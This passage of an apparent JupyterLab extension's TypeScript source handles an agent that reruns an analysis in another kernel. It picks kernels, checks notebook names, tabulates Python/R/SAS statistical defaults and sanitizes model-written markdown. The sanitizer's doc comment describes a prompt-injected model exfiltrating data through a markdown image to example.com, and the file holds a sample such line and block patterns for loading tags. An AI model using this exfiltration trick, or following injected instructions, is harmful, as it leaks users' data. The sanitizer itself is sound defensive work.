import { PathExt } from '@jupyterlab/coreutils';
import { removeMath } from '@jupyterlab/rendermime';

import { numbersIn } from './claims';
import { languageOf } from './languages';

/**
 * An agent that works in another notebook (design iteration 1.69): "Would I
 * get the same results in R?" makes a notebook beside the first with another
 * kernel, runs the analysis there, and brings back a comparison of the
 * estimates. This module holds what needs no view: the kernels that the
 * question is offered for, the defaults that differ between Python, R and
 * SAS, and the comparison, checked against the outputs of both notebooks.
 */

/** A kernelspec as the server lists it (`/api/kernelspecs`). */
export interface IKernelSpecLike {
  name: string;
  display_name: string;
  language: string;
  argv?: readonly string[];
  metadata?: { [key: string]: unknown } | null;
}

/** A kernel of the server, as the question and the agent's prompt name it. */
export interface IKernelChoice {
  /** The kernelspec's name, such as xr. */
  name: string;
  /** Its name in JupyterLab, such as "R 4.4.3 (xr)". */
  displayName: string;
  /** The kernelspec's language: python, R, sas. */
  language: string;
  /** The language's name in the view's messages: Python, R, SAS. */
  label: string;
  /** It runs in Whybook's sandbox (design iteration 1.46). */
  sandboxed: boolean;
  /** The program that the kernelspec starts: kernels that share it are one interpreter. */
  program: string;
}

/**
 * The names of kernel-sandbox's provisioner, in a kernelspec's metadata. The
 * sandboxed copies that Whybook 0.9 and earlier wrote name whybook-sandbox.
 */
const SANDBOX = new Set(['kernel-sandbox', 'whybook-sandbox']);

/**
 * What the command of a sandboxed copy starts with after a Python, since
 * kernel-sandbox 0.3.0; the copied kernel's own command follows it.
 */
const GUARD = ['-m', 'kernel_sandbox.guard', '--'];

/** The program that a kernelspec's command starts, after kernel-sandbox's guard. */
function programOf(argv: readonly string[]): string | undefined {
  const guarded = GUARD.every((part, index) => argv[index + 1] === part);
  return guarded ? argv[GUARD.length + 1] : argv[0];
}

/** The language's name in the view's messages: python gives Python. */
export function languageLabel(language: string): string {
  const known = languageOf(language)?.label;
  if (known) {
    return known;
  }
  return language ? language.charAt(0).toUpperCase() + language.slice(1) : '';
}

/** The kernels of the server, in the order it lists them. */
export function kernelChoices(
  specs: Record<string, IKernelSpecLike | undefined> | null | undefined
): IKernelChoice[] {
  const choices: IKernelChoice[] = [];
  for (const spec of Object.values(specs ?? {})) {
    if (!spec?.name) {
      continue;
    }
    const argv = spec.argv ?? [];
    const provisioner = (
      spec.metadata?.kernel_provisioner as
        { provisioner_name?: unknown } | undefined
    )?.provisioner_name;
    choices.push({
      name: spec.name,
      displayName: spec.display_name || spec.name,
      language: spec.language ?? '',
      label: languageLabel(spec.language ?? ''),
      sandboxed: typeof provisioner === 'string' && SANDBOX.has(provisioner),
      program: programOf(argv) ?? spec.name
    });
  }
  return choices;
}

/** "Would I get the same results in R?", with the kernel that would answer it. */
export interface ICrossQuestion {
  /** The id of the question: one per kernel. */
  id: string;
  text: string;
  kernel: IKernelChoice;
  /** Another language, or another version of the same language. */
  kind: 'language' | 'version';
}

/**
 * The questions "Would I get the same results in <language>?" of a notebook
 * whose kernel is `current`: one for each language of the server's kernels
 * other than the notebook's, and one for each other interpreter of the
 * notebook's language, such as a newer Python. A copy of the notebook's own
 * interpreter, such as its sandboxed twin, is never offered. Of the kernels of one interpreter, the one in
 * the sandbox answers for a sandboxed notebook, and the other one otherwise.
 */
export function crossQuestions(
  current: string | null,
  choices: IKernelChoice[]
): ICrossQuestion[] {
  const own = choices.find(choice => choice.name === current) ?? null;
  const lower = (text: string) => text.toLowerCase();
  const groups = new Map<string, IKernelChoice[]>();
  for (const choice of choices) {
    if (choice.name === current) {
      continue;
    }
    if (
      own &&
      lower(own.language) === lower(choice.language) &&
      own.program === choice.program
    ) {
      continue;
    }
    const key = `${lower(choice.language)}\u0000${choice.program}`;
    groups.set(key, [...(groups.get(key) ?? []), choice]);
  }
  const sandboxed = own?.sandboxed ?? false;
  const picked = [...groups.values()].map(
    group => group.find(choice => choice.sandboxed === sandboxed) ?? group[0]
  );
  // A language with two interpreters names each by its kernel.
  const perLanguage = new Map<string, number>();
  for (const choice of picked) {
    const key = lower(choice.language);
    perLanguage.set(key, (perLanguage.get(key) ?? 0) + 1);
  }
  const questions = picked.map((choice): ICrossQuestion => {
    const sameLanguage =
      !!own && lower(own.language) === lower(choice.language);
    const named =
      sameLanguage || (perLanguage.get(lower(choice.language)) ?? 0) > 1;
    return {
      id: `crosskernel:${choice.name}`,
      text: `Would I get the same results in ${named ? choice.displayName : choice.label}?`,
      kernel: choice,
      kind: sameLanguage ? 'version' : 'language'
    };
  });
  return questions.sort(
    (a, b) =>
      Number(a.kind === 'version') - Number(b.kind === 'version') ||
      a.text.localeCompare(b.text)
  );
}

/**
 * The kernels that the menu of the kernel's name lists (design iteration
 * 1.68, B1): the notebook's own first, then at most `count` others to switch
 * to. The kernels used most recently
 * come first, then the other environments of the notebook's language, then
 * the rest by name.
 */
export function menuKernels(
  current: string | null,
  choices: IKernelChoice[],
  recent: string[],
  count = 3
): IKernelChoice[] {
  const own = choices.find(choice => choice.name === current);
  const language = own?.language.toLowerCase() ?? null;
  const sandboxed = own?.sandboxed ?? false;
  const rank = (choice: IKernelChoice) => {
    const used = recent.indexOf(choice.name);
    return used >= 0 ? used : Number.MAX_SAFE_INTEGER;
  };
  // Then a kernel in the sandbox, or out of it, as the notebook's is.
  const others = choices
    .filter(choice => choice.name !== current)
    .sort(
      (a, b) =>
        rank(a) - rank(b) ||
        Number(b.language.toLowerCase() === language) -
          Number(a.language.toLowerCase() === language) ||
        Number(b.sandboxed === sandboxed) - Number(a.sandboxed === sandboxed) ||
        a.displayName.localeCompare(b.displayName)
    )
    .slice(0, count);
  return own ? [own, ...others] : others;
}

/** The kernels used most recently, the newest first, with this one added. */
export function withRecent(
  recent: string[],
  name: string,
  keep = 10
): string[] {
  return [name, ...recent.filter(item => item !== name)].slice(0, keep);
}

/** The kernels as the agent's prompt lists them. */
export function promptKernels(
  choices: IKernelChoice[],
  current: string | null
): Record<string, unknown>[] {
  return choices.map(choice => ({
    name: choice.name,
    display_name: choice.displayName,
    language: choice.language,
    sandboxed: choice.sandboxed,
    ...(choice.name === current ? { current: true } : {})
  }));
}

/**
 * Where the notebook that the agent asks for goes: beside the first, with a
 * name that ends in .ipynb, or why not.
 */
export function newNotebookPath(
  first: string,
  requested: string
): { path: string } | { error: string } {
  // The name goes into the first line of each module that the agent writes.
  if (/[\p{Cc}\p{Zl}\p{Zp}]/u.test(requested)) {
    return { error: 'the name must have no line break or control character' };
  }
  const name = requested.trim();
  if (!name.endsWith('.ipynb') || name === '.ipynb') {
    return { error: 'the name must end in .ipynb' };
  }
  if (/[\\/]/.test(name) || name.startsWith('.')) {
    return {
      error: "the notebook goes beside the analyst's: give a file name alone"
    };
  }
  const path = PathExt.join(PathExt.dirname(first), name);
  if (path === first) {
    return { error: "that is the analyst's notebook: choose another name" };
  }
  return { path };
}

/** The folder of the files that a kernel of this language writes: from_python/. */
export function framesFolder(label: string): string {
  return `from_${label.toLowerCase().replace(/[^a-z0-9]+/g, '_') || 'kernel'}`;
}

/** Whether a notebook's name is JupyterLab's name for a new one: Untitled, Untitled3. */
export function isUntitled(stem: string): boolean {
  return /^untitled\d*$/i.test(stem.trim());
}

/**
 * The title of the notebook that the agent makes: the heading of the
 * analyst's notebook, else its name. A notebook that is still JupyterLab's
 * "Untitled" gives no title: then the title that the agent gave, else the
 * words of the name that it chose, without the language. "Untitled, in R"
 * headed the R notebook of the first NHEFS video.
 */
export function notebookTitle(options: {
  heading: string | null;
  first: string;
  given: string;
  requested: string;
  label: string;
}): string {
  if (options.heading) {
    return options.heading;
  }
  const stem = PathExt.basename(options.first, '.ipynb');
  if (!isUntitled(stem)) {
    return stem;
  }
  const given = options.given.replace(/\s+/g, ' ').trim().slice(0, 80);
  if (given && !isUntitled(given)) {
    return given;
  }
  const words = PathExt.basename(options.requested, '.ipynb')
    .split(/[._\-\s]+/)
    .filter(word => word && word.toLowerCase() !== options.label.toLowerCase());
  const text = words.join(' ');
  if (!text || isUntitled(words[0] ?? '')) {
    return stem;
  }
  return text.charAt(0).toUpperCase() + text.slice(1);
}

/**
 * The first cell of the notebook that the agent makes: its title, and which
 * question it answers, about which notebook, with which kernel. The view
 * writes it, not the model.
 */
export function introText(options: {
  title: string;
  question: string;
  first: string;
  kernel: IKernelChoice;
  /** Whether the notebook holds a review of the first one. */
  review?: boolean;
}): string {
  const { title, question, first, kernel, review } = options;
  return inertMarkdown(
    [
      review ? `# Review of ${title}` : `# ${title}, in ${kernel.label}`,
      '',
      `Whybook's agent made this notebook for the question "${question}", asked in ${PathExt.basename(first)}. The cells after this one are the agent's, and ${kernel.displayName} runs them.`
    ].join('\n'),
    // The new notebook goes into the folder of the first.
    first
  );
}

/**
 * Markdown with a model's text in it, made so that nothing in it loads from
 * another host by itself when the cell shows, in Whybook or in JupyterLab's
 * notebook. JupyterLab's sanitizer keeps images, video, audio, image inputs
 * and CSS backgrounds with a URL, so a model that a prompt injection steers
 * could write `![x](https://example.com/?d=...)` and send data out with no
 * click.
 *
 * An image at a path relative to the notebook stays, such as
 * `![plot](figures/plot.png)` or `<img src="plot.png" width="300">`, since the
 * notebook's own server sends it: its path goes up with `..` only as far as
 * `notebook`, the notebook's path from the server's root, is deep. So do the
 * tags that load nothing, such as `<span style="color: #c00">`, `<sub>`,
 * `<br>` and `<details>`, with attributes that load nothing, no class and a
 * style that can neither place nor hide the tag, and a link written as
 * `<https://...>`. Any other image shows as its text, `!\[x](...)`, and any
 * other tag as its text, `&lt;img ...>`. A tag stays only in the plain form
 * that every HTML parser reads the same way: `<img/src=...>`, which a browser
 * reads as an image with a source, shows as text. Links, code, bold, lists and
 * tables render as before; in a code span, a tag that does not stay shows its
 * `&lt;`.
 *
 * The filter reads the text that marked reads in JupyterLab, which takes the
 * math out first and puts it back into the HTML, so formulas stay as written.
 * A piece of math with a `"`, or inside a tag that stays, would add to an
 * attribute there, so it goes back as text, which marked escapes. The words
 * after a code fence, which JupyterLab writes into a class, are cut to the
 * first. JupyterLab draws a mermaid block in the page, so one that could load
 * an address or style the page, and one in a list or a quote, shows as code.
 */
export function inertMarkdown(text: string, notebook = ''): string {
  const depth = folderDepth(notebook);
  let source = plainFences(text.replace(/\r\n?/g, '\n'));
  for (let round = 0; round < MATH_ROUNDS; round++) {
    const { text: plain, math } = removeMath(source);
    const { text: shown, kept } = inertTags(plain, depth);
    const asText = piecesAsText(plain, math, kept);
    if (!asText.size) {
      const output = putBack(shown, math);
      return readAlike(output, shown, math)
        ? output
        : withoutMath(source, depth);
    }
    source = putBack(plain, math, asText);
  }
  return withoutMath(source, depth);
}

/** The rounds in which pieces of math go back as text before all of them do. */
const MATH_ROUNDS = 3;

/** A marker of removeMath for a piece of math, as replaceMath finds it. */
const MARKERS = /@@(\d+)@@/g;

/** A piece that removeMath keeps for text that looks like its own marker. */
const LITERAL_MARKER = /^@@\d+@@$/;

/** The escapes that removeMath writes into a piece of math. */
const MATH_ESCAPES: Record<string, string> = { lt: '<', gt: '>', amp: '&' };

/**
 * The text with each image and tag that would load shown as its text, and
 * the start and end of each tag that stays.
 */
function inertTags(
  text: string,
  depth: number
): { text: string; kept: [number, number][] } {
  const parts: string[] = [];
  const kept: [number, number][] = [];
  let done = 0;
  const start = /!\[|<(?=[A-Za-z/!?])/g;
  for (let found = start.exec(text); found; found = start.exec(text)) {
    const at = found.index;
    const tag = found[0] === '<';
    const annotation = tag ? classAnnotation(text, at) : 0;
    if (annotation) {
      start.lastIndex = at + annotation;
      continue;
    }
    const length = tag ? keptTag(text, at, depth) : keptImage(text, at, depth);
    if (length) {
      if (tag) {
        kept.push([at, at + length]);
      }
      start.lastIndex = at + length;
      continue;
    }
    parts.push(text.slice(done, at), tag ? '&lt;' : '!\\[');
    done = at + found[0].length;
  }
  parts.push(text.slice(done));
  return { text: parts.join(''), kept };
}

/** The annotations of a class in a mermaid diagram: <<interface>>. */
const CLASS_ANNOTATION = /^<(?:interface|abstract|service|enumeration)>>/i;

/**
 * The length of a class's annotation whose second `<` is at `at`, or 0. As
 * HTML it is an element that no browser knows, with no attribute, so it
 * loads nothing where marked does not read the block as a diagram.
 */
function classAnnotation(text: string, at: number): number {
  if (text[at - 1] !== '<') {
    return 0;
  }
  return CLASS_ANNOTATION.exec(text.slice(at, at + 16))?.[0].length ?? 0;
}

/**
 * The pieces of math that go back as text: one with a `"`, which would end an
 * attribute that marked writes, and one inside a tag that stays, where its
 * spaces and quotes would add attributes.
 */
function piecesAsText(
  plain: string,
  math: string[],
  kept: [number, number][]
): Set<number> {
  const asText = new Set<number>();
  const isMath = (index: number) =>
    math[index] !== undefined && !LITERAL_MARKER.test(math[index]);
  math.forEach((piece, index) => {
    if (isMath(index) && piece.includes('"')) {
      asText.add(index);
    }
  });
  let tag = 0;
  for (const marker of plain.matchAll(MARKERS)) {
    const at = marker.index ?? 0;
    while (tag < kept.length && kept[tag][1] <= at) {
      tag++;
    }
    const index = Number(marker[1]);
    if (tag < kept.length && kept[tag][0] <= at && isMath(index)) {
      asText.add(index);
    }
  }
  return asText;
}

/**
 * The text with each marker of removeMath replaced by its piece of math as it
 * was written, or as text for the pieces of `asText`.
 */
function putBack(
  text: string,
  math: string[],
  asText: Set<number> = new Set()
): string {
  const written: string[] = [];
  const piece = (index: number): string => {
    if (written[index] === undefined) {
      // A piece holds the markers of text that looked like one, kept before it.
      const own = math[index]
        .replace(/&(lt|gt|amp);/g, (_, name: string) => MATH_ESCAPES[name])
        .replace(MARKERS, (marker, inner: string) =>
          Number(inner) < index ? piece(Number(inner)) : marker
        );
      written[index] = asText.has(index) ? mathAsText(own) : own;
    }
    return written[index];
  };
  return text.replace(MARKERS, (marker, found: string) =>
    math[Number(found)] === undefined ? marker : piece(Number(found))
  );
}

/**
 * Math as text in which removeMath finds no math and that marked shows as
 * written: `\$` for each dollar sign, `\\&#40;` for `\\(` and `\begin\{` for
 * `\begin{`.
 */
function mathAsText(math: string): string {
  return math
    .replace(/\$/g, () => '\\$')
    .replace(
      /\\\\([()[\]])/g,
      (_, bracket: string) => `\\\\&#${bracket.charCodeAt(0)};`
    )
    .replace(/\\(begin|end)\{/gi, (_, word: string) => `\\${word}\\{`);
}

/** Whether JupyterLab's removeMath splits the output where the filter did. */
function readAlike(output: string, shown: string, math: string[]): boolean {
  const again = removeMath(output);
  return (
    again.text === shown &&
    again.math.length === math.length &&
    again.math.every((piece, index) => piece === math[index])
  );
}

/** The text filtered with every piece of math as text. */
function withoutMath(source: string, depth: number): string {
  const { text: plain, math } = removeMath(mathAsText(source));
  return putBack(inertTags(plain, depth).text, math);
}

/** How many folders deep a notebook is, from its path from the server's root. */
function folderDepth(notebook: string): number {
  return PathExt.dirname(notebook)
    .split('/')
    .filter(part => part && part !== '.' && part !== '..').length;
}

/** The marks of a list or a quote that may stand before a code fence: `> `, `1. `. */
const BEFORE_FENCE = /(?:[ \t]*(?:>|[-*+]|\d{1,9}[.)]))*[ \t]*/.source;

/** A line that opens or closes a code fence: what stands before it, the fence, and its words. */
const FENCE_LINE = new RegExp(`^(${BEFORE_FENCE})(\`{3,}|~{3,})(.*)$`, 'gm');

/**
 * The text with the words after each code fence cut to the first, and with
 * `text` for a mermaid block that JupyterLab should not draw.
 */
function plainFences(text: string): string {
  // Text made to slow the check down: past this many characters read, a diagram shows as code.
  let unread = 4 * text.length;
  const drawn = (from: number, fence: string): boolean => {
    if (unread <= 0) {
      return false;
    }
    const diagram = diagramText(text, from, fence);
    unread -= diagram.length;
    return plainDiagram(diagram);
  };
  return text.replace(
    FENCE_LINE,
    (
      line: string,
      before: string,
      fence: string,
      words: string,
      at: number
    ) => {
      // Marked reads backticks after a fence of backticks as code, not as a fence.
      if (fence[0] === '`' && words.includes('`')) {
        return line;
      }
      let word = /^[ \t]*([A-Za-z0-9_+-]*)/.exec(words)?.[1] ?? '';
      // In a list or a quote, where a block ends depends on what stands before it.
      if (
        word === 'mermaid' &&
        (before || !drawn(at + line.length + 1, fence))
      ) {
        word = 'text';
      }
      return word === words.trim() ? line : `${before}${fence}${word}`;
    }
  );
}

/**
 * The text of a mermaid block of the top level that starts at `from`, up to
 * its closing fence as marked finds it, or to the end of the text.
 */
function diagramText(text: string, from: number, fence: string): string {
  const mark = fence[0] === '~' ? '~' : '`';
  const closing = new RegExp(`^ {0,3}${mark}{${fence.length},} *$`, 'gm');
  closing.lastIndex = from;
  const end = closing.exec(text);
  return text.slice(from, end ? end.index : text.length);
}

/**
 * What shows a diagram as code: what can make mermaid load an address or
 * style the page while JupyterLab draws the diagram, at JupyterLab's strict
 * security level.
 */
const DIAGRAM_REFUSED = [
  // An init directive or a front matter sets the diagram's CSS.
  /%%\{/,
  /^\s*---/,
  /url\(/i,
  // An address: http://, or // for the page's own scheme.
  /\/\//,
  // Links, image shapes and an actor's icon in a sequence diagram.
  /\b(?:click|href|callback|img|icon)\b/i,
  // An HTML tag in a label, which mermaid's sanitizer keeps.
  /<[A-Za-z/!?]/,
  // An escape of CSS, JSON or YAML, which can spell any of these.
  /\\/
];

/**
 * The two tags of a diagram that load nothing: a line break in a label,
 * with no attribute, and the annotation of a class, such as <<interface>>.
 */
const DIAGRAM_PLAIN_TAGS =
  /<br\s*\/?>|<<(?:interface|abstract|service|enumeration)>>/gi;

/** Whether a diagram loads nothing when mermaid draws it. */
function plainDiagram(diagram: string): boolean {
  const checked = diagram.replace(DIAGRAM_PLAIN_TAGS, ' ');
  return DIAGRAM_REFUSED.every(rule => !rule.test(checked));
}

/** The HTML tags that load nothing by themselves. */
const INERT_TAGS = new Set([
  'a',
  'abbr',
  'b',
  'bdi',
  'bdo',
  'big',
  'blockquote',
  'br',
  'caption',
  'center',
  'cite',
  'code',
  'col',
  'colgroup',
  'dd',
  'del',
  'details',
  'dfn',
  'div',
  'dl',
  'dt',
  'em',
  'figcaption',
  'figure',
  'font',
  'h1',
  'h2',
  'h3',
  'h4',
  'h5',
  'h6',
  'hr',
  'i',
  'img',
  'ins',
  'kbd',
  'li',
  'mark',
  'ol',
  'p',
  'pre',
  'q',
  'rp',
  'rt',
  'ruby',
  's',
  'samp',
  'small',
  'span',
  'strike',
  'strong',
  'sub',
  'summary',
  'sup',
  'table',
  'tbody',
  'td',
  'tfoot',
  'th',
  'thead',
  'time',
  'tr',
  'tt',
  'u',
  'ul',
  'var',
  'wbr'
]);

/**
 * The attributes that load nothing. An image's `src`, a link's `href` and
 * `style` have checks of their own; any other attribute, such as `srcset`,
 * `poster` or `background`, makes its tag show as text. So does `class`,
 * since a class of the page can place a tag over it.
 */
const INERT_ATTRIBUTES = new Set([
  'abbr',
  'align',
  'alt',
  'bgcolor',
  'border',
  'cellpadding',
  'cellspacing',
  'color',
  'colspan',
  'datetime',
  'dir',
  'face',
  'height',
  'lang',
  'open',
  'rel',
  'reversed',
  'rowspan',
  'scope',
  'size',
  'span',
  'start',
  'target',
  'title',
  'type',
  'valign',
  'width'
]);

/** The CSS functions of colours, which load nothing. */
const CSS_FUNCTIONS = new Set([
  'hsl',
  'hsla',
  'hwb',
  'lab',
  'lch',
  'oklab',
  'oklch',
  'rgb',
  'rgba'
]);

/**
 * The style properties that can neither place nor hide a tag: colours, fonts,
 * text decoration and alignment, borders, padding, margins and sizes.
 */
const STYLE_PROPERTIES = new Set([
  'background',
  'background-color',
  'border',
  'border-bottom',
  'border-collapse',
  'border-color',
  'border-left',
  'border-radius',
  'border-right',
  'border-spacing',
  'border-style',
  'border-top',
  'border-width',
  'color',
  'font',
  'font-family',
  'font-size',
  'font-style',
  'font-variant',
  'font-weight',
  'height',
  'margin',
  'margin-bottom',
  'margin-left',
  'margin-right',
  'margin-top',
  'max-height',
  'max-width',
  'min-height',
  'min-width',
  'padding',
  'padding-bottom',
  'padding-left',
  'padding-right',
  'padding-top',
  'text-align',
  'text-decoration',
  'text-decoration-color',
  'text-decoration-line',
  'text-decoration-style',
  'text-decoration-thickness',
  'vertical-align',
  'width'
]);

/** A value of a style property with no escape, character reference, comment or rule. */
const STYLE_VALUE = /^[A-Za-z0-9_\s#.,%()/+!'"-]*$/;

// HTML's own spaces: a parser reads any other character, such as a no-break
// space, as part of a name. A value without quotes ends where HTML ends it.
// No value holds `<`, `>`, `[` or `]`, and no link or title of an image holds
// `[`, `(` or `!` either: if JupyterLab's markdown parser read a kept tag,
// image or link as plain text, no image could start inside it.
const START_TAG =
  /<([A-Za-z][A-Za-z0-9]*)((?:[ \t\n\f\r]+[A-Za-z][A-Za-z0-9-]*(?:[ \t\n\f\r]*=[ \t\n\f\r]*(?:"[^"<>[\]]*"|'[^'<>[\]]*'|[^ \t\n\f\r"'=<>`[\]]+))?)*)[ \t\n\f\r]*\/?>/y;
const ATTRIBUTE =
  /([A-Za-z][A-Za-z0-9-]*)(?:[ \t\n\f\r]*=[ \t\n\f\r]*("[^"<>[\]]*"|'[^'<>[\]]*'|[^ \t\n\f\r"'=<>`[\]]+))?/g;
const END_TAG = /<\/([A-Za-z][A-Za-z0-9]*)[ \t\n\f\r]*>/y;
const AUTOLINK = /<https?:\/\/[A-Za-z0-9._~:/?#@$&'*+,;=%-]*>/y;
const IMAGE =
  /!\[[^[\]\\<>\n]*\]\(([^ \t\n\f\r()<>"'\\]+)(?:[ \t]+"[^"\\<>\n[\]()!]*")?\)/y;

/**
 * Whether an address is a path relative to the notebook: no scheme, no host,
 * no backslash and no character reference, so that the browser cannot read
 * another host into it.
 */
const RELATIVE = /^(?![/\\])[A-Za-z0-9._~%!$+,;=@?#/-]+$/;

/** A marker of removeMath in an address, which a piece of math would replace. */
const MARKER = /@@\d+@@/;

/**
 * Whether an image's address is a file of the notebook's server: a relative
 * path whose `..` go up only as far as the notebook's folder is deep. The path
 * is decoded once, as JupyterLab's resolver decodes it before it joins the
 * path to `/files/`.
 */
function localAddress(address: string, depth: number): boolean {
  if (!RELATIVE.test(address) || MARKER.test(address)) {
    return false;
  }
  let path: string;
  try {
    path = decodeURIComponent(address.split(/[?#]/)[0]);
  } catch {
    return false;
  }
  if (/[\\\p{Cc}]/u.test(path)) {
    return false;
  }
  let level = depth;
  for (const part of path.split('/')) {
    if (part === '..') {
      level--;
      if (level < 0) {
        return false;
      }
    } else if (part && part !== '.') {
      level++;
    }
  }
  return true;
}

/** The length of the tag at `at` when it loads nothing, else 0. */
function keptTag(text: string, at: number, depth: number): number {
  AUTOLINK.lastIndex = at;
  const link = AUTOLINK.exec(text);
  if (link) {
    return link[0].length;
  }
  END_TAG.lastIndex = at;
  const end = END_TAG.exec(text);
  if (end) {
    return INERT_TAGS.has(end[1].toLowerCase()) ? end[0].length : 0;
  }
  START_TAG.lastIndex = at;
  const tag = START_TAG.exec(text);
  const name = tag?.[1].toLowerCase() ?? '';
  if (!tag || !INERT_TAGS.has(name)) {
    return 0;
  }
  for (const [, key, quoted] of tag[2].matchAll(ATTRIBUTE)) {
    const attribute = key.toLowerCase();
    const value = (quoted ?? '').replace(/^(["'])([^]*)\1$/, '$2');
    const inert =
      INERT_ATTRIBUTES.has(attribute) ||
      (attribute === 'href' && name === 'a') ||
      (attribute === 'src' && name === 'img' && localAddress(value, depth)) ||
      (attribute === 'style' && inertStyle(value));
    if (!inert) {
      return 0;
    }
  }
  return tag[0].length;
}

/** The length of the image at `at` when its address is a local file, else 0. */
function keptImage(text: string, at: number, depth: number): number {
  IMAGE.lastIndex = at;
  const image = IMAGE.exec(text);
  return image && localAddress(image[1], depth) ? image[0].length : 0;
}

/**
 * Whether a style loads nothing and can neither place nor hide its tag: each
 * property is one of STYLE_PROPERTIES, with no escape or character reference,
 * no function but those of colours, so no `url()` or `calc()`, and no
 * negative margin.
 */
function inertStyle(style: string): boolean {
  return style.split(';').every(declaration => {
    if (!declaration.trim()) {
      return true;
    }
    const colon = declaration.indexOf(':');
    const property = declaration.slice(0, colon).trim().toLowerCase();
    const value = declaration.slice(colon + 1);
    return (
      colon > 0 &&
      STYLE_PROPERTIES.has(property) &&
      STYLE_VALUE.test(value) &&
      (value.match(/[A-Za-z0-9_-]*\(/g) ?? []).every(call => {
        const name = call.slice(0, -1).toLowerCase();
        return !name || CSS_FUNCTIONS.has(name);
      }) &&
      !(property.startsWith('margin') && /-[\d.]/.test(value))
    );
  });
}

/** What a kernel has, as its kernel_facts program says, for the agent. */
export interface IKernelFacts {
  /** The language and its version: "R 4.4.3", "Python 3.12.13". */
  language: string | null;
  parquet: boolean;
  /** The packages installed: "pandas 3.0.6" in Python, "stats" in R. */
  packages: string[];
}

/** The facts of kernel_facts.py or kernel_facts.R, in one form. */
export function kernelFacts(value: unknown): IKernelFacts {
  const facts = (value ?? {}) as {
    language?: unknown;
    parquet?: unknown;
    packages?: unknown;
  };
  const packages = Array.isArray(facts.packages)
    ? facts.packages.map(String)
    : facts.packages && typeof facts.packages === 'object'
      ? Object.entries(facts.packages as Record<string, unknown>).map(
          ([name, version]) =>
            typeof version === 'string' ? `${name} ${version}` : name
        )
      : [];
  return {
    language: typeof facts.language === 'string' ? facts.language : null,
    parquet: facts.parquet === true,
    packages: packages.slice(0, 300)
  };
}

/** A language of the table of defaults. */
export type DefaultsLanguage = 'python' | 'r' | 'sas';

/** A default that differs between Python, R and SAS: a row of 1.69's table. */
export interface ILanguageDefault {
  id: string;
  /** What the default is about. */
  topic: string;
  python: string;
  r: string;
  sas: string;
  /** The pairs of languages whose defaults agree. */
  same: [DefaultsLanguage, DefaultsLanguage][];
  /** Code that makes the default matter, in any of the three languages. */
  calls: RegExp;
}

/**
 * The defaults that differ between the languages, as design iteration 1.69
 * keeps them. The rows on numpy, pandas, patsy, scikit-learn, statsmodels
 * and base R were checked with those packages; those on lme4, lmerTest,
 * car, MASS, ordinal and SAS come from their documentation.
 */
export const LANGUAGE_DEFAULTS: ILanguageDefault[] = [
  {
    id: 'reference-level',
    topic: 'The reference level of a factor',
    python:
      'The first level: patsy sorts the levels, and keeps a pandas category\'s order. Its sort puts "B" before "a".',
    r: 'The first level of the factor, sorted in the locale\'s order: in an English locale, "a" before "B".',
    sas: 'The last level, in PROC GLM and PROC MIXED: the estimate of a factor with two levels changes its sign.',
    same: [],
    calls:
      /~|\bC\(|factor\(|relevel\(|Categorical|category|\bCLASS\b|PROC\s+(GLM|MIXED|GENMOD|LOGISTIC|GLIMMIX)/i
  },
  {
    id: 'sums-of-squares',
    topic: 'Sums of squares',
    python: "Type I in statsmodels' anova_lm, by default.",
    r: "Type I in anova(); type II in car's Anova().",
    sas: 'Types I and III in PROC GLM; type 3 tests in PROC MIXED.',
    same: [['python', 'r']],
    calls: /anova_lm|\banova\(|\bAnova\(|PROC\s+(GLM|ANOVA|MIXED)/i
  },
  {
    id: 'mixed-df',
    topic: 'The degrees of freedom of a mixed model',
    python: "None: statsmodels' MixedLM gives z tests.",
    r: "lme4 gives no p-value; lmerTest gives Satterthwaite's, and Kenward and Roger's on request.",
    sas: "The containment method by default when the model has a RANDOM statement; Satterthwaite's or Kenward and Roger's on request.",
    same: [],
    calls: /mixedlm|MixedLM|\blmer\(|\bglmer\(|\blme\(|PROC\s+(MIXED|GLIMMIX)/i
  },
  {
    id: 'random-covariance',
    topic: 'The covariance of random effects',
    python:
      'Estimated: MixedLM with a random slope (re_formula) estimates both variances and their covariance.',
    r: "Estimated: lme4's (month | patient_id) does the same.",
    sas: "Left out by default: the RANDOM statement's TYPE=VC; TYPE=UN estimates it.",
    same: [['python', 'r']],
    calls: /re_formula|\(\s*[\w.]+\s*\|\s*[\w.]+\s*\)|\bRANDOM\b/i
  },
  {
    id: 'percentile',
    topic: 'A percentile',
    python:
      "Linear between the ordered values, Hyndman and Fan's type 7, in numpy and pandas.",
    r: 'Type 7 in quantile(), and the eight others on request.',
    sas: "PCTLDEF=5 in PROC UNIVARIATE: the average at a jump of the empirical distribution, Hyndman and Fan's type 2.",
    same: [['python', 'r']],
    calls: /quantile|percentile|PCTLDEF|PROC\s+UNIVARIATE|bootstrap/i
  },
  {
    id: 'logistic-level',
    topic: 'The level that a logistic model predicts',
    python:
      "y = 1 in statsmodels' Logit; the second of the sorted classes in scikit-learn.",
    r: 'The second level of a factor in glm(), since the first counts as failure.',
    sas: "The lower value by default in PROC LOGISTIC, y = 0 for 0 and 1, unless DESCENDING or EVENT='1'.",
    same: [['python', 'r']],
    calls: /Logit|\blogit\(|LogisticRegression|binomial|PROC\s+LOGISTIC/i
  },
  {
    // A scorecard of 30,000 card holders with amounts in NT dollars: scikit-learn
    // stopped at 100 iterations and gave the age effect the opposite sign to glm().
    id: 'logistic-iterations',
    topic: 'When a logistic fit stops',
    python:
      "After 100 iterations of lbfgs in scikit-learn's LogisticRegression (max_iter), with a ConvergenceWarning and the estimates it reached; after 35 of Newton's method in statsmodels' Logit.",
    r: 'At convergence in glm(), by reweighted least squares, with 25 iterations at most (glm.control) and a warning when they run out.',
    sas: 'At convergence in PROC LOGISTIC, by Fisher scoring, with 25 iterations at most (MAXITER=).',
    same: [['r', 'sas']],
    calls: /Logit|\blogit\(|LogisticRegression|binomial|PROC\s+LOGISTIC/i
  },
  {
    id: 'logistic-penalty',
    topic: 'A penalty on a logistic fit',
    python:
      "scikit-learn's LogisticRegression shrinks the coefficients by default, an L2 penalty with C = 1.0; statsmodels' Logit does not.",
    r: 'glm() does not shrink the coefficients.',
    sas: 'PROC LOGISTIC does not shrink them, unless FIRTH asks for its correction.',
    same: [['r', 'sas']],
    calls: /LogisticRegression/
  },
  {
    id: 'ordinal-sign',
    topic: 'The sign of an ordinal model',
    python: "statsmodels' OrderedModel: logit P(Y ≤ j) = cut_j - xβ.",
    r: "MASS's polr and ordinal's clm: the same.",
    sas: 'PROC LOGISTIC: logit P(Y ≤ j) = α_j + xβ, the opposite sign.',
    same: [['python', 'r']],
    calls: /OrderedModel|\bpolr\(|\bclm\(|PROC\s+LOGISTIC/i
  },
  {
    id: 'standard-deviation',
